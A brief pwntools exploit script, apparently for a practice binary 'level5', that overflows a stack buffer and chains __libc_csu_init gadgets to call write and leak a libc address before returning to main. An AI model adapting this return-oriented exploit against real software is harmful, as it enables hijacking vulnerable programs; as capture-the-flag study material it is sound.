import sys

from pwn import context, ELF, p64

context.update(arch="amd64", os="linux")
elf = ELF("./level5", checksec=False)
CSU_END = 0x40061A
CSU_FRONT = 0x400600
MAIN = elf.symbols["main"]
WRITE_GOT = elf.got["write"]


def csu(rbx, rbp, r12, r13, r14, r15, last):
    p = b"A" * 0x88
    p += p64(CSU_END)
    p += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    p += p64(CSU_FRONT)
    p += b"B" * 0x38
    p += p64(last)
    return p


sys.stdout.buffer.write(csu(0, 1, WRITE_GOT, 8, WRITE_GOT, 1, MAIN))
